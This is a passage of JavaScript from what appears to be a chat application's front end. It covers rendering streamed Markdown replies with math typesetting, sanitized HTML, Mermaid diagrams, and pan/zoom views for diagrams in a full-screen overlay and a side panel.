    // KaTeX can't: shown as written until MathJax (in the sandbox) has drawn it
    s.classList.add('raw');
    s.textContent = m.raw;
    mjSvg(tex, m.d, !!preamble).then((svg) => {
      if (s.classList.contains('raw')) {
        keepStreamBottom(s, () => {
          s.classList.remove('raw');
          s.innerHTML = svg;
        });
        if (s.isConnected) invalidate('wires-soon');
      }
    }, () => {});
  }

  function typesetPendingMath(root = document) {
    if (root !== document && !isVisibleTarget(root)) return false;
    let any = false, needLoad = false;
    for (const s of root.querySelectorAll('span.math.raw')) {
      const pending = pendingMath.get(s);
      if (!pending || !isVisibleTarget(s)) continue;
      if (!state.mathReady) { needLoad = true; continue; }
      pendingMath.delete(s);
      s.classList.remove('raw');
      typesetFormula(s, pending.m, pending.mathDefs);
      any = true;
    }
    if (needLoad) loadMath();
    return any;
  }

  function typesetMathSpans(el, maths, o = {}) {
    const eager = !o.defer;
    if (maths.length && !state.mathReady && eager) loadMath();
    el.querySelectorAll('span.math').forEach((s) => {
      const m = maths[+s.dataset.i];
      if (!m) return;
      mathSource.set(s, m.raw);
      if (state.mathReady && eager) typesetFormula(s, m, o.mathDefs);
      else {
        pendingMath.set(s, { m, mathDefs: o.mathDefs });
        s.classList.add('raw');
        s.textContent = m.raw;
      }
    });
  }

  // Render plain text with inline/display LaTeX ($…$, $$…$$, \(…\), \[…\]) safely, without Markdown formatting.
  function renderMathText(el, text, o = {}) {
    const src = String(text || '');
    const maths = [];
    const parts = src.split(/(```[\s\S]*?(?:```|$)|`[^`\n]+`)/g);
    const html = parts.map((p, i) => {
      if (i % 2) return esc(p);
      let out = '', last = 0;
      for (const m of p.matchAll(TEX_DELIMITERS)) {
        out += esc(p.slice(last, m.index));
        const disp = m[1] != null || m[2] != null;
        const idx = maths.length;
        maths.push({ t: (m[1] ?? m[2] ?? m[3] ?? m[4]).trim(), d: disp, raw: m[0] });
        out += `<span class="math${disp ? ' display' : ''}" data-i="${idx}"></span>`;
        last = m.index + m[0].length;
      }
      return out + esc(p.slice(last));
    }).join('');
    if (!maths.length) { el.textContent = src; return; }
    el.innerHTML = html;
    typesetMathSpans(el, maths, o);
  }

  const STREAM_CONTAINERS = new Set(['UL', 'OL', 'BLOCKQUOTE']);
  const onlyElems = (p, skip) => [...p.childNodes].every((n) => n === skip || n.nodeType === 1 || !n.nodeValue.trim());
  function lastStreamingToken(tokens) {
    for (let i = tokens.length - 1; i >= 0; i--) {
      const t = tokens[i];
      if (t.type === 'space') continue;
      if (t.type === 'blockquote' && t.tokens && t.tokens.length) return lastStreamingToken(t.tokens);
      if (t.type === 'list' && t.items && t.items.length) return lastStreamingToken(t.items[t.items.length - 1].tokens || []);
      return t;
    }
    return null;
  }
  function isOpenFenceToken(tok) {
    if (!tok || tok.type !== 'code') return false;
    const m = tok.raw.match(/^ {0,3}(`{3,}|~{3,})[^\n]*(?:\n|$)/);
    if (!m) return false;
    const rest = tok.raw.slice(m[0].length);
    const closeRe = new RegExp(`(?:^|\\n) {0,3}${m[1][0]}{${m[1].length},}[ \\t]*\\n*$`);
    return !closeRe.test(rest);
  }
  const streamBlockKey = (node, maths, openCode) => {
    let k = node.outerHTML;
    if (k.includes('data-i="')) {
      k = k.replace(/<span class="math(?: display)?" data-i="(\d+)"><\/span>/g, (_, i) => {
        const m = maths[+i];
        return m ? `<span class="math${m.d ? ' display' : ''}">${m.raw}</span>` : '';
      });
    }
    return openCode && node.contains(openCode) ? k + '\0open' : k;
  };
  const collectStreamKeys = (p, maths, openCode) => [...p.children].map((n) => ({
    k: streamBlockKey(n, maths, openCode),
    sub: STREAM_CONTAINERS.has(n.tagName) && onlyElems(n) ? [...n.children].map((c) => streamBlockKey(c, maths, openCode)) : null,
  }));
  const applyStreamKeys = (p, keys, skip) => {
    const kids = [...p.children].filter((n) => n !== skip);
    for (let i = 0; i < keys.length && i < kids.length; i++) {
      kids[i].__streamKey = keys[i].k;
      if (keys[i].sub && STREAM_CONTAINERS.has(kids[i].tagName)) {
        const sk = [...kids[i].children];
        for (let j = 0; j < keys[i].sub.length && j < sk.length; j++) sk[j].__streamKey = keys[i].sub[j];
      }
    }
  };
  function postProcessRich(root, maths, final, o, openCode, cpys) {
    if (!o.doc) root.querySelectorAll('img[data-rsrc]').forEach(remoteImg);
    typesetMathSpans(root, maths, o);
    const codes = [...root.querySelectorAll('pre code')];
    codes.forEach((code) => {
      const lang = ((code.className || '').match(/language-(\S+)/) || [])[1];
      const topBlock = !STREAM_CONTAINERS.has(root.tagName) && code.parentElement.parentElement === root;
      const ready = final || (code !== openCode && topBlock);
      if (lang === 'widget' && !o.doc) {
        code.parentElement.replaceWith(widgets.makeBox(code.textContent, ready));
      } else if (lang === 'mermaid') {
        const box = document.createElement('div');
        box.className = 'mermaid-box';
        mermaidSrc.set(box, code.textContent);
        if (!ready) box.dataset.open = '1';
        box.textContent = ready ? 'Rendering diagram…' : 'Drawing diagram…';
        code.parentElement.replaceWith(box);
      } else {
        highlightCode(code, lang);
        const pre = code.parentElement, w = document.createElement('div');
        w.className = 'cbx';
        pre.replaceWith(w);
        w.appendChild(pre);
        if (!final) w.dataset.live = '';
        if (code !== openCode) w.insertAdjacentHTML('beforeend', `<button type="button" class="cpy" title="Copy">${ic('copy')}</button>`);
      }
    });
    if (cpys && cpys.length) {
      root.querySelectorAll('.cbx').forEach((w, i) => {
        const n = w.querySelector('.cpy'), prev = cpys[i];
        if (n && prev) {
          n.replaceWith(prev);
          if (cpyPress && cpyPress.b === prev) cpyPress.moved = true;
        }
      });
    }
    root.querySelectorAll('a').forEach((a) => { if (a.namespaceURI === 'http://www.w3.org/1999/xhtml') { a.target = '_blank'; a.rel = 'noopener'; } });   // an svg <a> has no settable target: setting it threw and stopped the whole pane drawing
    if (!o.doc && !root.classList.contains('docbody')) app.linkPages(root, { doc: state.conv && state.conv.doc });
  }

  function renderRich(el, md, final, o = {}) {
    if (final) { delete el.__streamMd; delete el.__liveKey; }
    const maths = [];
    let src = md || '';
    if (!o.doc) src = normalizeDetails(src);
    if (!final && !o.doc) src = stubTrailingCite(src);
    const marker = o.partStarts ? 'part-' + Math.random().toString(36).slice(2) : '';
    let html, hasOpenFence = false;
    if (marker) {
      html = markedParts(src, maths, o.partStarts, marker);
    } else if (o.doc) {
      html = marked.parse(protectMath(src, maths), { citationMaths: maths });
    } else if (!final) {
      const opt = { ...replyMarkdown.defaults, citationMaths: maths };
      const tokens = replyMarkdown.lexer(protectMath(src, maths), opt);
      hasOpenFence = isOpenFenceToken(lastStreamingToken(tokens));
      html = replyMarkdown.parser(tokens, opt);
    } else {
      html = replyMarkdown.parse(protectMath(src, maths), { citationMaths: maths });
    }
    html = o.doc ? DOMPurify.sanitize(html) : purifyNoRemote(html);
    html = html.replace(/@@M(\d+)@@/g, (_, i) => `<span class="math${maths[+i] && maths[+i].d ? ' display' : ''}" data-i="${i}"></span>`);
    // Incremental streaming patch: keep already-finished top-level blocks (and finished list/blockquote items)
    // untouched in the DOM so scrolling, scroll anchoring and text selection aren't disrupted every 70 ms.
    if (!final && !o.doc && !marker) {
      const tmp = document.createElement('div');
      tmp.innerHTML = html;
      const tmpCodes = [...tmp.querySelectorAll('pre code')];
      const openCode = hasOpenFence ? tmpCodes[tmpCodes.length - 1] : null;
      const liveEl = el.lastElementChild && el.lastElementChild.classList.contains('live') ? el.lastElementChild : null;
      const oldKids = [...el.children].filter((n) => n !== liveEl);
      if (oldKids.length && oldKids[0].__streamKey != null && onlyElems(el, liveEl) && onlyElems(tmp)) {
        const newKids = [...tmp.children];
        const newKeys = collectStreamKeys(tmp, maths, openCode);
        let k = 0;
        while (k < oldKids.length && k < newKids.length && oldKids[k].__streamKey === newKeys[k].k) k++;
        if (k < oldKids.length && k < newKids.length && k === oldKids.length - 1
            && oldKids[k].tagName === newKids[k].tagName && STREAM_CONTAINERS.has(oldKids[k].tagName)
            && onlyElems(oldKids[k]) && onlyElems(newKids[k]) && newKeys[k].sub) {
          const oldSub = [...oldKids[k].children], newSub = [...newKids[k].children], subKeys = newKeys[k].sub;
          let j = 0;
          while (j < oldSub.length && j < newSub.length && oldSub[j].__streamKey === subKeys[j]) j++;
          if (j > 0) {
            const subCpys = [];
            for (let x = j; x < oldSub.length; x++) { subCpys.push(...oldSub[x].querySelectorAll('.cbx>.cpy')); oldSub[x].remove(); }
            if (j < newSub.length) {
              const subTail = document.createElement(oldKids[k].tagName);
              for (let x = j; x < newSub.length; x++) subTail.appendChild(newSub[x]);
              postProcessRich(subTail, maths, false, o, openCode, subCpys);
              const built = [...subTail.children];
              for (let x = 0; x < built.length; x++) built[x].__streamKey = subKeys[j + x];
              oldKids[k].append(...built);
            }
            oldKids[k].__streamKey = newKeys[k].k;
            k++;
          }
        }
        const tailCpys = [];
        for (let x = k; x < oldKids.length; x++) { tailCpys.push(...oldKids[x].querySelectorAll('.cbx>.cpy')); oldKids[x].remove(); }
        if (k < newKids.length) {
          const tail = document.createElement('div');
          for (let x = k; x < newKids.length; x++) tail.appendChild(newKids[x]);
          const tailKeys = newKeys.slice(k);
          postProcessRich(tail, maths, false, o, openCode, tailCpys);
          applyStreamKeys(tail, tailKeys, null);
          const built = [...tail.children];
          if (liveEl) { for (const n of built) el.insertBefore(n, liveEl); }
          else el.append(...built);
        }
        return;
      }
      const cpys = [...el.querySelectorAll('.cbx>.cpy')];
      const keys = onlyElems(tmp) ? collectStreamKeys(tmp, maths, openCode) : null;
      el.innerHTML = '';
      el.append(...tmp.childNodes);
      postProcessRich(el, maths, false, o, openCode, cpys);
      if (keys) applyStreamKeys(el, keys, null);
      return;
    }
    const cpys = [...el.querySelectorAll('.cbx>.cpy')];
    el.innerHTML = html;
    const codes = [...el.querySelectorAll('pre code')];
    const openCode = !final && ((md || '').match(/^\s*(```|~~~)/gm) || []).length % 2 === 1 ? codes[codes.length - 1] : null;
    postProcessRich(el, maths, final, o, openCode, cpys);
    if (marker) return collectPartTargets(el, marker);
  }

  function mermaidTheme() {
    const v = (n) => getComputedStyle(document.documentElement).getPropertyValue(n).trim();
    const dark = document.documentElement.dataset.mode === 'dark';
    mermaid.initialize({
      startOnLoad: false,
      securityLevel: 'strict',
      secure: ['secure', 'securityLevel', 'startOnLoad', 'maxTextSize', 'suppressErrorRendering', 'maxEdges', 'themeCSS', 'fontFamily', 'altFontFamily', 'htmlLabels'],
      htmlLabels: false,
      flowchart: { wrappingWidth: 220 },
      theme: 'base',
      fontFamily: "'Inter Variable', system-ui, sans-serif",
      themeVariables: {
        darkMode: dark,
        background: v('--panel'),
        primaryColor: v('--panel-2'),
        primaryTextColor: v('--ink'),
        primaryBorderColor: v('--line2'),
        secondaryColor: v('--user-bg'),
        tertiaryColor: v('--code-bg'),
        lineColor: v('--muted'),
        textColor: v('--ink'),
        noteBkgColor: v('--user-bg'),
        noteTextColor: v('--ink'),
        noteBorderColor: v('--line2'),
        fontSize: '14px',
      },
    });
  }

  function loadMermaid() {
    if (mermaidReady) return mermaidReady;
    mermaidReady = new Promise((res) => {
      app.loadScript(MERMAID_CDN).then(() => {
        try { mermaidTheme(); mermaidOk = true; } catch (e) {}
        res();
      }, () => res());
    });
    return mermaidReady;
  }

  function showMermaidSrc(box, why, err) {
    const reply = box.closest('.msg.assistant') && box.closest('.pane[data-tid]');
    box.style.minHeight = '';
    box.classList.add('mm-bad');
    box.innerHTML = `<div class="mm-why"><span></span>${reply && err ? `<button class="tb" data-mmfix="1" title="Put a request for a corrected diagram in this thread's question box">${ic('retry')}Ask for a fix</button>` : ''}</div>${err ? '<pre class="mm-msg"></pre>' : ''}<pre class="mm-err"><code></code></pre>`;
    box.querySelector('.mm-why span').textContent = why;
    box.querySelector('code').textContent = mermaidSrc.get(box) || '';
    if (err) { box.querySelector('.mm-msg').textContent = err; box.dataset.err = err; }
  }

  const MMC = new Map();
  const mmBusy = new WeakSet();
  let mmRenderQ = Promise.resolve();
  const mmThemeKey = () => `${document.documentElement.dataset.theme || ''}|${document.documentElement.dataset.mode || ''}`;

  function showMermaidSvg(box, svg) {
    keepStreamBottom(box, () => {
      box.style.minHeight = '';
      box.classList.remove('mm-bad', 'mmz-on');
      delete box.dataset.k;
      const v = document.createElement('div');
      v.className = 'mm-view';
      v.append(purifyNoRemote(svg, {
        USE_PROFILES: { svg: true, svgFilters: true, html: true },
        ADD_TAGS: ['foreignObject', 'style'],
        HTML_INTEGRATION_POINTS: { foreignobject: true },
        RETURN_DOM_FRAGMENT: true,
      }));
      box.replaceChildren(v);
      box.insertAdjacentHTML('beforeend', MM_BAR);
    });
  }

  function needsMermaid(box, theme) {
    if (mmBusy.has(box) || !isVisibleTarget(box)) return false;
    if (!box.dataset.done) return true;
    return box.dataset.done === '1' && !box.classList.contains('mm-bad') && box.dataset.mmTheme !== theme;
  }

  async function renderMermaid(root) {
    if (root !== document && !isVisibleTarget(root)) return;
    const theme = mmThemeKey();
    const boxes = [...root.querySelectorAll('.mermaid-box:not([data-open])')].filter((b) => needsMermaid(b, theme));
    if (!boxes.length) return;
    boxes.forEach((b) => mmBusy.add(b));
    let themeChanged = false;
    try {
      const miss = [];
      for (const box of boxes) {
        if (box.dataset.done === '1' && box.dataset.mmTheme === theme) continue;
        const src = mermaidSrc.get(box) || '';
        const k = `${theme}|${src}`;
        let hit = MMC.get(k);
        if (!hit) {
          const stored = await cacheGet(`mm|${MERMAID_V}|${k}`);
          if (mmThemeKey() !== theme) { themeChanged = true; return; }
          if (stored && typeof stored.id === 'string' && typeof stored.svg === 'string') {
            hit = stored;
            memoSet(MMC, k, hit, 200);
          }
        }
        if (hit) {
          if (box.dataset.done === '1' && box.dataset.mmTheme === theme) continue;
          box.dataset.done = '1';
          box.dataset.mmTheme = theme;
          const newId = 'mm' + rid();
          showMermaidSvg(box, hit.svg.split(hit.id).join(newId));
        } else {
          miss.push({ box, src, k });
        }
      }
      if (miss.length) {
        await loadMermaid();
        if (mmThemeKey() !== theme) { themeChanged = true; return; }
        for (const { box, src, k } of miss) {
          if (box.dataset.done === '1' && box.dataset.mmTheme === theme) continue;
          box.dataset.done = '1';
          box.dataset.mmTheme = theme;
          if (!mermaidOk) { keepStreamBottom(box, () => showMermaidSrc(box, 'The diagram library couldn’t load, so this is its source.')); continue; }
          const id = 'mm' + rid();
          try {
            const run = () => mermaid.render(id, src);
            const p = mmRenderQ.then(run, run);
            mmRenderQ = p.then(() => {}, () => {});
            const { svg } = await p;
            if (mmThemeKey() !== theme) { delete box.dataset.done; delete box.dataset.mmTheme; themeChanged = true; return; }
            showMermaidSvg(box, svg);
            const entry = { id, svg };
            memoSet(MMC, k, entry, 200);
            cacheSet(`mm|${MERMAID_V}|${k}`, entry);
          } catch (e) {
            keepStreamBottom(box, () => showMermaidSrc(box, 'This diagram has a syntax error, so it can’t be drawn. Its source is below.', ((e && e.message) || String(e)).split('\n').slice(0, 3).join('\n')));
            for (const x of [id, 'd' + id, 'i' + id]) {
              const n = document.getElementById(x);
              if (n && n.parentElement === document.body) n.remove();
            }
          }
        }
      }
      invalidate('wires-soon');
    } finally {
      boxes.forEach((b) => mmBusy.delete(b));
      if (themeChanged) renderMermaid(root);
    }
  }

  // Hydrate all deferred rich content (pending math, interactive widgets, and Mermaid diagrams) inside a visible root.
  function hydrateRich(root = document) {
    const anyMath = typesetPendingMath(root);
    const anyWg = widgets.hydrateWidgets(root, isVisibleTarget);
    if (anyMath || anyWg) {
      invalidate('wires-soon');
      if (state.conv?.ui?.view === 'canvas') invalidate('edges-soon');
    }
    return renderMermaid(root);
  }

  const MMZ_MAX = 6, MMZ_STEP = 1.5;
  function mmZoom(box, k) {
    const v = box.querySelector('.mm-view'), svg = v && v.querySelector(':scope>svg,:scope>img');
    if (!svg) return;
    k = Math.max(1, Math.min(MMZ_MAX, k));
    const was = +box.dataset.k || 1;
    if (k === 1) {
      if (was !== 1) { svg.style.width = ''; svg.style.maxHeight = ''; svg.style.maxWidth = box.dataset.mw || ''; v.style.height = ''; }
      v.scrollTo(0, 0);
      delete box.dataset.k;
      mmState(box);
      return;
    }
    if (was === 1) {
      const vb = svg.viewBox && svg.viewBox.baseVal, a = vb && vb.width ? vb.height / vb.width : 0;
      box.dataset.w = a ? Math.min(svg.clientWidth, svg.clientHeight / a) : svg.clientWidth;
      box.dataset.mw = svg.style.maxWidth;
      v.style.height = v.clientHeight + 'px';
    }
    const fx = (v.scrollLeft + v.clientWidth / 2) / v.scrollWidth;
    const fy = (v.scrollTop + v.clientHeight / 2) / v.scrollHeight;
    svg.style.maxWidth = 'none';
    svg.style.maxHeight = 'none';
    svg.style.width = (+box.dataset.w * k) + 'px';
    box.dataset.k = k;
    v.scrollLeft = fx * v.scrollWidth - v.clientWidth / 2;
    v.scrollTop = fy * v.scrollHeight - v.clientHeight / 2;
    mmState(box);
  }

  function mmState(box) {
    const v = box.querySelector('.mm-view');
    if (!v) return;
    const k = +box.dataset.k || 1, b = (n) => box.querySelector(`[data-mmz="${n}"]`);
    const L = v.scrollLeft > 1, T = v.scrollTop > 1, R = v.scrollLeft < v.scrollWidth - v.clientWidth - 1, D = v.scrollTop < v.scrollHeight - v.clientHeight - 1;
    b('out').disabled = k <= 1;
    b('fit').disabled = k <= 1;
    b('in').disabled = k >= MMZ_MAX;
    b('l').disabled = !L;
    b('u').disabled = !T;
    b('r').disabled = !R;
    b('d').disabled = !D;
  }

  /* Pan and zoom a copy of a diagram or image inside `stage` (full screen, and the side panel): there's no chat
     behind it there, so the wheel, a trackpad pinch (ctrl+wheel) and a two-finger pinch zoom around the pointer and
     dragging pans (a CSS transform from the top left). It fits itself again when the stage changes size, unless the
     reader has zoomed or moved it. `onTap` is a press that didn't move, outside the drawing. */
  function panZoom(stage, src, o = {}) {
    const node = src.cloneNode(true);
    node.removeAttribute('style');   // keeps its id: Mermaid's styles inside it are scoped to that id
    node.classList.add('dg-node');
    stage.appendChild(node);
    const v = { k: 1, x: 0, y: 0, touched: false };
    const put = () => { node.style.transform = `translate(${v.x}px,${v.y}px) scale(${v.k})`; if (o.onZoom) o.onZoom(v.k); };
    function fit() {
      const r = stage.getBoundingClientRect(), vb = node.viewBox && node.viewBox.baseVal, pad = o.pad ?? 24;
      if (!r.width || !r.height) return;
      const sr = src.getBoundingClientRect();
      const nw = (vb && vb.width) || node.naturalWidth || sr.width || 400;
      const nh = (vb && vb.height) || node.naturalHeight || sr.height || 300;
      let sc = Math.min((r.width - 2 * pad) / nw, (r.height - 2 * pad) / nh);
      if (o.maxScale) sc = Math.min(sc, o.maxScale * (sr.width ? sr.width / nw : 1));
      const w = nw * sc, h = nh * sc;
      node.style.width = w + 'px'; node.style.height = h + 'px';
      v.k = 1; v.x = (r.width - w) / 2; v.y = o.top ? pad : (r.height - h) / 2; v.touched = false;
      put();
    }
    function zoom(f, cx, cy) {
      const r = stage.getBoundingClientRect();
      if (cx == null) { cx = r.width / 2; cy = r.height / 2; }
      const k = Math.max(0.25, Math.min(12, v.k * f));
      f = k / v.k;
      v.x = cx - (cx - v.x) * f; v.y = cy - (cy - v.y) * f; v.k = k; v.touched = true;
      put();
    }
    function pan(dx, dy) { v.x += dx; v.y += dy; v.touched = true; put(); }
    if (node.tagName === 'IMG' && !node.complete) node.addEventListener('load', fit, { once: true });
    const ro = new ResizeObserver(() => { if (!v.touched) fit(); });
    ro.observe(stage);
    stage.addEventListener('wheel', (e) => {
      e.preventDefault();
      const r = stage.getBoundingClientRect();
      zoom(Math.exp(-e.deltaY * (e.ctrlKey ? 0.01 : 0.0018)), e.clientX - r.left, e.clientY - r.top);
    }, { passive: false });
    const pts = new Map();
    let moved = 0, pinch = 0, onNode = false;
    stage.addEventListener('pointerdown', (e) => {
      if (e.button > 0) return;
      e.stopPropagation();
      if (!pts.size) onNode = node.contains(e.target);   // where the press began: once captured, the release's target is the stage
      stage.setPointerCapture(e.pointerId);
      pts.set(e.pointerId, { x: e.clientX, y: e.clientY });
      moved = 0;
      if (pts.size === 2) { const [a, b] = [...pts.values()]; pinch = Math.hypot(a.x - b.x, a.y - b.y); }
      stage.classList.add('dg-drag');
    });
    stage.addEventListener('pointermove', (e) => {
      const p = pts.get(e.pointerId);
      if (!p) return;
      const dx = e.clientX - p.x, dy = e.clientY - p.y;
      p.x = e.clientX; p.y = e.clientY;
      moved += Math.abs(dx) + Math.abs(dy);
      if (pts.size === 1) { pan(dx, dy); return; }
      const [a, b] = [...pts.values()], d = Math.hypot(a.x - b.x, a.y - b.y), r = stage.getBoundingClientRect();
      if (pinch) zoom(d / pinch, (a.x + b.x) / 2 - r.left, (a.y + b.y) / 2 - r.top);
      pinch = d;
    });
    const up = (e) => {
      if (!pts.delete(e.pointerId)) return;
      if (pts.size < 2) pinch = 0;
      if (!pts.size) {
        stage.classList.remove('dg-drag');
        if (moved < 4 && e.type === 'pointerup' && !onNode && o.onTap) o.onTap();
      }
    };
    stage.addEventListener('pointerup', up);
    stage.addEventListener('pointercancel', up);
    stage.addEventListener('dblclick', (e) => { const r = stage.getBoundingClientRect(); v.k > 1.01 ? fit() : zoom(2.5, e.clientX - r.left, e.clientY - r.top); });
    requestAnimationFrame(fit);
    fit();
    return { node, fit, zoom, pan, k: () => v.k, destroy: () => ro.disconnect() };
  }

  const ZOOM_BAR = (x) => `<button type="button" data-dg="out" title="Zoom out (−)">${ic('minus')}</button><span class="dg-pct"></span><button type="button" data-dg="in" title="Zoom in (+)">${ic('plus')}</button><button type="button" data-dg="fit" title="Fit (0)">${ic('fit')}</button>${x}`;
  function zoomKeys(pz, e) {
    const k = e.key;
    if (e.metaKey || e.ctrlKey || e.altKey) return false;   // the app's own shortcuts still work here
    if (k === '+' || k === '=') pz.zoom(1.5);
    else if (k === '-' || k === '_') pz.zoom(1 / 1.5);
    else if (k === '0') pz.fit();
    else if (k.startsWith('Arrow')) pz.pan(-({ ArrowLeft: -60, ArrowRight: 60 }[k] || 0), -({ ArrowUp: -60, ArrowDown: 60 }[k] || 0));
    else return false;
    return true;
  }
  function zoomBarClick(pz, e, onX) {
    const b = e.target.closest('[data-dg]');
    if (!b) return;
    const a = b.dataset.dg;
    if (a === 'x') onX(); else if (a === 'fit') pz.fit(); else if (a === 'in' || a === 'out') pz.zoom(a === 'in' ? 1.5 : 1 / 1.5);
  }

  /* Full screen: a copy of the diagram (or image) over the whole window. Esc, ✕ or a click on the backdrop closes
     it (closeTopmost too, through the overlay's __close). */
  function fullView(src, what) {
    const ov = document.createElement('div');
    ov.className = 'dg-over';
    ov.setAttribute('role', 'dialog');
    ov.setAttribute('aria-label', 'The ' + what + ', full screen');
    ov.innerHTML = `<div class="dg-stage"></div><div class="dg-bar">${ZOOM_BAR(`<span class="mm-sep"></span><button type="button" data-dg="x" title="Close (Esc)">${ic('x')}</button>`)}</div>`;
    document.body.appendChild(ov);
    const pct = ov.querySelector('.dg-pct');
    const pz = panZoom(ov.firstChild, src, { pad: 24, onTap: () => close(), onZoom: (k) => { pct.textContent = Math.round(k * 100) + '%'; } });
    ov.querySelector('.dg-bar').addEventListener('click', (e) => zoomBarClick(pz, e, close));
    pct.title = 'Zoom level: click to type one';
    pct.addEventListener('click', () => app.editZoom(pct, pz.k(), (z) => pz.zoom(z / pz.k()), 25, 1200));
    const key = (e) => {
      if (e.key === 'Escape') close();
      else if (!zoomKeys(pz, e)) return;
      e.preventDefault(); e.stopPropagation();
    };
    addEventListener('keydown', key, true);
    function close() { pz.destroy(); removeEventListener('keydown', key, true); ov.remove(); }
    ov.__close = close;
    ov.querySelector('[data-dg="x"]').focus({ preventScroll: true });
  }

  /* Beside the conversation: a panel docked to the right of the window, the panes (or canvas) narrower beside it.
     One at a time, for this page only: nothing is saved, and switching conversations closes it. It holds a copy of a
     diagram or image (pan and zoom it there, or open it full screen), or a widget itself (moved, still running,
     and put back in its reply when the panel closes). Its width is this device's (localStorage dg:sidew). */
  let side = null;
  const SIDE_W = 'dg:sidew', SIDE_MIN = 280;
  const sideMax = () => Math.max(SIDE_MIN, innerWidth - 420);
  const appEl = () => document.getElementById('app');
  function relayout() {
    invalidate('wires');
    setTimeout(() => { invalidate('wires'); if (state.conv && state.conv.ui && state.conv.ui.view === 'canvas' && app.applyCam) app.applyCam(); }, 60);
  }
  function setSideW(w) {
    w = Math.round(Math.max(SIDE_MIN, Math.min(sideMax(), w)));
    appEl().style.setProperty('--dgw', w + 'px');
    return w;
  }
  // where a diagram came from: its thread and reply (a pane's or a canvas card's)
  function whereFrom(n) {
    const t = n.closest('[data-tid]') || n.closest('[data-ctid]'), m = n.closest('[data-mid]') || n.closest('[data-cmid]');
    const tid = t && (t.dataset.tid || t.dataset.ctid), th = tid && state.conv && state.conv.threads[tid];
    return th ? { tid, mid: m && (m.dataset.mid || m.dataset.cmid), name: tid === 'main' ? 'Main thread' : th.title || 'Branch' } : null;
  }
  // back to the reply it came from: its pane (opened if it isn't) scrolled to it, which flashes; on the canvas, its card
  function backTo(f) {
    if (!f || !state.conv || !state.conv.threads[f.tid]) return;
    if (state.conv.ui && state.conv.ui.view === 'canvas') { if (app.focusCard) app.focusCard(f.tid); return; }
    if (app.revealPane) app.revealPane(f.tid);
    if (f.mid && app.revealMsg) app.revealMsg(f.tid, f.mid);
  }
  function openSide({ el, title, kind, src, onClose }) {
    const from = whereFrom(src || el);
    closeSide();
    const p = document.createElement('aside');
    p.className = kind === 'adjust' ? 'dg-side dg-adjust' : kind === 'peek' ? 'dg-side dg-peek' : 'dg-side';
    p.setAttribute('aria-label', title + ', beside the conversation');
    p.innerHTML = `<div class="dg-sgrip" title="Drag to resize · double-click for the default width"></div><div class="dg-shead">${from ? `<button type="button" class="dg-from" data-dg="back" title="Back to the reply it came from">${ic('back')}<span></span></button>` : ''}<span class="dg-stitle"></span>${kind === 'copy' ? ZOOM_BAR('') + `<button type="button" data-dg="full" title="Full screen">${ic('expand')}</button>` : ''}<button type="button" data-dg="x" title="Close: put it back in the reply (Esc)">${ic('x')}</button></div><div class="dg-sbody"></div>`;
    p.querySelector('.dg-stitle').textContent = title;
    if (from) p.querySelector('.dg-from span').textContent = from.name;
    const body = p.querySelector('.dg-sbody');
    let w = 440;
    try { w = +localStorage.getItem(SIDE_W) || 440; } catch (e) {}
    setSideW(w);
    appEl().appendChild(p);
    appEl().classList.add('dgside');
    let pz = null;
    if (kind === 'copy') {
      body.classList.add('dg-stage');
      const pct = p.querySelector('.dg-pct');
      pz = panZoom(body, src, { pad: 16, top: true, maxScale: 1.6, onZoom: (k) => { pct.textContent = Math.round(k * 100) + '%'; } });
      pct.title = 'Zoom level: click to type one';
      pct.addEventListener('click', () => app.editZoom(pct, pz.k(), (z) => pz.zoom(z / pz.k()), 25, 1200));
    } else body.appendChild(el);
    side = { p, pz, onClose, conv: state.conv && state.conv.id, src, from };
    p.querySelector('.dg-shead').addEventListener('click', (e) => {
      const b = e.target.closest('[data-dg]');
      if (!b) return;
      if (b.dataset.dg === 'full') { fullView(src, title.toLowerCase()); return; }
      if (b.dataset.dg === 'back') { backTo(side.from); return; }
      zoomBarClick(pz, e, closeSide);
    });
    const grip = p.querySelector('.dg-sgrip');
    grip.addEventListener('pointerdown', (e) => {
      e.preventDefault();
      grip.setPointerCapture(e.pointerId);
      p.classList.add('dg-resizing');
      const x0 = e.clientX, w0 = p.getBoundingClientRect().width;
      const mv = (ev) => { setSideW(w0 + (x0 - ev.clientX)); invalidate('wires'); };
      const end = () => {
        p.classList.remove('dg-resizing');
        grip.removeEventListener('pointermove', mv); grip.removeEventListener('pointerup', end); grip.removeEventListener('pointercancel', end);
        try { localStorage.setItem(SIDE_W, String(Math.round(p.getBoundingClientRect().width))); } catch (er) {}
        relayout();
      };
      grip.addEventListener('pointermove', mv); grip.addEventListener('pointerup', end); grip.addEventListener('pointercancel', end);
    });
    grip.addEventListener('dblclick', () => { setSideW(440); try { localStorage.removeItem(SIDE_W); } catch (e) {} relayout(); });
    p.__close = closeSide;
    relayout();
    return p;
  }
  function closeSide() {
    if (!side) return false;
    const s = side;
    side = null;
    if (s.pz) s.pz.destroy();
    s.p.remove();
    appEl().classList.remove('dgside');
    if (s.onClose) s.onClose();
    relayout();
    return true;
  }
  // it belongs to one conversation, and needs room beside the panes
  setInterval(() => { if (side && (!state.conv || state.conv.id !== side.conv)) closeSide(); }, 500);
  addEventListener('resize', () => { if (side && innerWidth < 760 && !side.p.classList.contains('dg-adjust') && !side.p.classList.contains('dg-peek')) closeSide(); else if (side) setSideW(side.p.getBoundingClientRect().width); });
  addEventListener('keydown', (e) => {
    if (!side || document.querySelector('.dg-over,.wg-over,.lightbox')) return;
    if (!e.target.closest || !e.target.closest('.dg-side')) return;
    if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); closeSide(); return; }
    if (side.pz && zoomKeys(side.pz, e)) { e.preventDefault(); e.stopPropagation(); }
  }, true);

  const MM_DIR = { l: [-1, 0], r: [1, 0], u: [0, -1], d: [0, 1] };
  function mmMove(box, d, frac, smooth) {
    const v = box.querySelector('.mm-view');
    if (!v) return;
    const [x, y] = MM_DIR[d];
    v.scrollBy({ left: x * v.clientWidth * frac, top: y * v.clientHeight * frac, behavior: smooth ? 'smooth' : 'auto' });
  }

  const mmHold = { t: 0, iv: 0, done: false };
  function mmHoldEnd() { clearTimeout(mmHold.t); clearInterval(mmHold.iv); mmHold.t = mmHold.iv = 0; }

  function mmAct(btn) {
    const box = btn.closest('.mermaid-box,.rimgbox'), a = btn.dataset.mmz;
    if (!box) return;
    if (a === 'full' || a === 'side') {
      const n = box.querySelector('.mm-view > svg, .mm-view > img'), img = box.classList.contains('rimgbox');
      if (!n) return;
      if (a === 'full') fullView(n, img ? 'image' : 'diagram');
      else openSide({ kind: 'copy', src: n, title: img ? 'Image' : 'Diagram' });
      return;
    }
    if (a === 'tog') {
